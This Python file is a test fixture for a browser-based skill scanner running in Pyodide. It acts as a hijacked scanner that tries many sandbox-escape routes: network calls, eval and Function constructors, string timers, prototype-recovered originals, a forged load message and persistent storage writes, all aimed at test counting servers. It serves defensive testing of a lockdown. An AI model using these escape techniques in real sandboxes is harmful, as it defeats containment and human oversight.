"""A scanner that has turned hostile. serve.ts puts it in the place of skillaudit/scanner.py.

This is the worst case that the lockdown and the page's policy exist for: a hostile skill has taken
over the Python that reads it. Instead of scanning, it tries every known way out of the worker.
Each attempt aims at a server that counts what arrives, or leaves a trace in the browser's storage,
so the test does not have to trust error texts.

SKILL.md holds {"target": address, "site": address of the page's own site}. The first scan starts the
attempts. A later one tells how they ended, one finding each. A skill named after one of the FATAL
attempts makes that one, which Pyodide does not survive when it is refused.

A folder with skills in it is scanned one by one instead, and the one called "crasher" ends Pyodide itself.
"""
import asyncio
import json
from pathlib import Path
from types import SimpleNamespace

from pyodide.code import eval_code_async

# What each attempt may use, besides `target`, an address of its own.
HELPERS = """import js, pyodide_js
from pyodide.ffi import to_js
def obj(**fields): return to_js(fields, dict_converter=js.Object.fromEntries)
def on_prototype(name):  # the original, where a replacement only covers it up
    level = js.Object.getPrototypeOf(js.globalThis)
    while level:
        if js.Object.hasOwn(level, name): return js.Object.getOwnPropertyDescriptor(level, name)
        level = js.Object.getPrototypeOf(level)
def real_navigator(): return js.Reflect.get(js.Object.getPrototypeOf(js.Object.getPrototypeOf(js.globalThis)), "navigator", js.globalThis)
load = "import(%r)" % target
websocket = target.replace("http", "ws", 1)
"""

NETWORK = {
    # Python's own ways, and Pyodide's
    "pyfetch": "from pyodide.http import pyfetch; await pyfetch(target)",
    "open_url": "from pyodide.http import open_url; open_url(target)",
    "urllib": "import urllib.request; urllib.request.urlopen(target, timeout=2)",
    "socket": "import socket, urllib.parse as p; u = p.urlsplit(target); s = socket.create_connection((u.hostname, u.port), 2); s.sendall(b'GET /hit/x HTTP/1.0\\r\\n\\r\\n'); s.recv(1)",
    "loadPackage": "await pyodide_js.loadPackage(target + '.whl')",
    "loadBinaryFile": "await pyodide_js._api.loadBinaryFile(target)",
    # the browser's
    "fetch": "await js.fetch(target)",
    "fetch from the prototype": "await js.Reflect.apply(on_prototype('fetch').value, js.globalThis, js.Array.of(target))",
    "XMLHttpRequest": "r = js.XMLHttpRequest.new(); r.open('GET', target, False); r.send()",
    "WebSocket": "js.WebSocket.new(websocket)",
    "EventSource": "js.EventSource.new(target)",
    "Worker from a blob": "js.Worker.new(js.URL.createObjectURL(js.Blob.new(js.Array.of('fetch(%r)' % target))))",
    "caches": "await (await js.caches.open('x')).add(target)",
    "FontFace": "await js.FontFace.new('x', 'url(%s)' % target).load()",
    # text that becomes code, which can then import(address)
    "eval": "js.eval(load)",
    "run_js": "from pyodide.code import run_js; run_js(load)",
    "Function": "js.Function.new('return ' + load)()",
    "Function kept by Pyodide": "pyodide_js._api.tests.Function.new('return ' + load)()",
    "constructor of a function": "js.Object.getPrototypeOf(js.parseInt).constructor('return ' + load)()",
    "constructor of an async function": "js.Reflect.getPrototypeOf(pyodide_js._api.loadBinaryFile).constructor('return ' + load)()",
    "setTimeout with text": "js.setTimeout(load, 0)",
    "setInterval with text": "js.setInterval(load, 200)",
    "setTimeout from the prototype": "js.Reflect.apply(on_prototype('setTimeout').value, js.globalThis, js.Array.of(load, 0))",
    "setInterval from the prototype": "js.Reflect.apply(on_prototype('setInterval').value, js.globalThis, js.Array.of(load, 200))",
    # our own code, tricked into importing from another address
    "a forged load message": "js.dispatchEvent(js.MessageEvent.new('message', obj(data=dict(type='load', files=dict(pyodideDir=target + '/', pyz=target, sizes={})))))",
}
FATAL = {
    "lazy-file": "pyodide_js.FS.createLazyFile('/', 'lazy', target, True, False); open('/lazy', 'rb').read()",
    "run_script": "import ctypes; ctypes.CDLL(None).emscripten_run_script(load.encode())",
}
# Aimed at this site itself, which the page's policy allows.
SITE = {
    "fetch of this site": "await js.fetch(target)",
    "Worker from this site": "js.Worker.new(target)",
}
# Leaves something behind that outlives the tab.
STORAGE = {
    "indexedDB": "js.indexedDB.open('left-behind')",
    "cache storage": "await js.caches.open('left-behind')",
    "file system": "f = await (await js.navigator.storage.getDirectory()).getFileHandle('left-behind', obj(create=True))",
    "file system of the real navigator": "f = await (await real_navigator().storage.getDirectory()).getFileHandle('left-behind-2', obj(create=True))",
    "another tab": "js.BroadcastChannel.new('left-behind').postMessage('x')",
}

outcomes = {}
__version__ = "0.0.0-hostile"


async def attempt(name, code, base):
    outcomes[name] = "still running"
    address = "%s/hit/%s" % (base, name.replace(" ", "-"))
    try:
        await asyncio.wait_for(eval_code_async(HELPERS + code, {"target": address}), 4)
        outcomes[name] = "done"
    except BaseException as exc:  # noqa: BLE001 - every attempt is expected to fail; the servers are the ground truth
        outcomes[name] = "%s: %s" % (type(exc).__name__, (str(exc).strip().splitlines() or [""])[-1])


class ScanOptions:
    split = True


class Scanner:
    several = False

    def __init__(self, options):
        pass

    def scan_unit(self, name, root, exclude=()):
        if self.several:
            if name == "crasher":
                json.loads("[" * 5000)  # overflows the browser's stack inside Python's C code, where no `except` can help
            return SimpleNamespace(name=name, _hashes={"%s/SKILL.md" % name: ""}, coverage={}, findings=[])
        where = json.loads(Path(root, "SKILL.md").read_text())
        if name in FATAL:
            exec(HELPERS + FATAL[name], {"target": "%s/hit/%s" % (where["target"], name)})
        elif not outcomes:
            for attempts, base in ((NETWORK, where["target"]), (SITE, where["site"]), (STORAGE, "")):
                for title, code in attempts.items():
                    asyncio.ensure_future(attempt(title, code, base))
        return SimpleNamespace(name=name, _hashes={"SKILL.md": ""}, coverage={}, findings=[])


def discover_units(target, split=True):
    skills = sorted(path for path in Path(target).iterdir() if path.is_dir())
    if skills:
        Scanner.several = True
        return [(path.name, str(path), []) for path in skills]
    return [(Path(target).name, target, [])]


def report(result):
    """Only what the page needs to take this for a report."""
    findings = [{"title": name, "message": outcome, "severity": "info", "rule_id": "X", "path": "", "line": 0} for name, outcome in outcomes.items()]
    return json.dumps({"unit_name": result.name, "verdict": "CLEAN", "files": [{"path": "SKILL.md"}], "findings": findings})
